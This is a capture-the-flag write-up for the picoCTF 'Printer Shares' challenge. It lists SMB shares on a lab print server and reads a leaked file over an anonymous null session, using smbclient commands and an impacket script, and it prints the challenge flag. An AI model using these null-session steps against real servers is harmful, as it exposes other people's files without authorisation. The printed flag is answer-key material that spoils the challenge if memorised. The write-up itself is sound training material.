# Printer Shares

## Overview

This is an **Easy General Skills** challenge from **picoCTF 2026**, made by *Janice He*.

The description says: "Oops! Someone accidentally sent an important file to a network printer—can you retrieve it from the print server?"

The printer runs an SMB file share on a non-standard port.

## Goal

List the SMB shares, connect anonymously to the public share, and read the leaked `flag.txt`.

## Tools Used

| Tool | What it does |
| --- | --- |
| `nc` | Checks that the challenge port is open. |
| `smbclient` | Lists SMB shares and downloads files. |
| Python + `impacket` | Alternative SMB client used here to read the share. |

## Important Concepts

- **SMB (Server Block Message/Server Message Block)** is a file-sharing protocol.
- **Null session:** an SMB login with no username or password (`-N` in smbclient, or empty credentials).
- A public share without authentication exposes its files to anyone who can reach the server.

## Step-by-Step Explanation

![The Printer Shares challenge page](images/challenge-overview.png)

### 1. Check the instance

After launching the instance, the page shows the host and port (for example `xebec.cylabacademy.net:37196`).

```bash
nc -vz xebec.cylabacademy.net 37196
```

### 2. List shares anonymously

With `smbclient`:

```bash
smbclient -L //xebec.cylabacademy.net -p 37196 -N
```

Expected output includes a `shares` disk share.

### 3. Connect to the share and download `flag.txt`

```bash
smbclient //xebec.cylabacademy.net/shares -p 37196 -N
```

Inside the SMB prompt:

```text
smb: \> ls
smb: \> get flag.txt
smb: \> exit
cat flag.txt
```

Using Python + `impacket` (the method used in this solve):

```python
from impacket.smbconnection import SMBConnection
import io

c = SMBConnection('xebec.cylabacademy.net', 'xebec.cylabacademy.net', sess_port=37196, timeout=10)
c.login('', '')   # anonymous/null session

for f in c.listPath('shares', '*'):
    name = f.get_longname()
    print(name, f.get_filesize())
    if name not in ('.', '..'):
        buf = io.BytesIO()
        c.getFile('shares', name, buf.write)
        print(buf.getvalue())
c.logoff()
```

The `shares` directory contains `dummy.txt` and `flag.txt`. Reading `flag.txt` gives the flag.

## Result

```text
academy{5mb_pr1nter_5h4re5_6f6353d3}
```

## What We Learned

- Network printers and print servers often expose SMB shares.
- Anonymous/null SMB sessions can leak files if the share is not protected.
- Always list shares and inspect public ones before trying harder attacks.
